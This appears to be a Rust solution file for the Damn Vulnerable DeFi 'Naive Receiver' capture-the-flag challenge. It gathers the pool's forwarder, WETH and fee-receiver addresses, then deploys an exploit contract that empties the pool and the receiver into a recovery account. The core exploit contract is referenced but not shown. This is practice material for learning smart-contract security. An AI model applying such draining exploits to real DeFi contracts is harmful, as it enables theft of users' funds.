//! Damn Vulnerable DeFi — Naive Receiver.
//!
//! Empty the pool and the receiver into the recovery account.

use ctf::Actor;
use ctf::ethereum::damn_vulnerable_defi::naive_receiver::*;

alloy::sol!(
    #[sol(rpc)]
    DvdExploits,
    "out/DvdExploits.sol/DvdExploits.json"
);

pub struct Exploit;

#[async_trait::async_trait]
impl ctf::Exploit for Exploit {
    type Target = Target;

    async fn attack(
        self,
        target: &Target,
        offender: &Actor,
    ) -> eyre::Result<()> {
        let provider = offender.provider();
        let pool = NaiveReceiverPool::new(target.address, provider.clone());
        let weth = pool.weth().call().await?;
        let forwarder = pool.trustedForwarder().call().await?;
        let fee_receiver = pool.feeReceiver().call().await?;

        let setup = crate::clanker::roles()?;
        DvdExploits::deploy(setup.provider().clone())
            .await?
            .naiveReceiver(
                target.address,
                forwarder,
                weth,
                target.receiver,
                fee_receiver,
                target.recovery,
            )
            .from(offender.address())
            .send()
            .await?
            .watch()
            .await?;
        Ok(())
    }
}
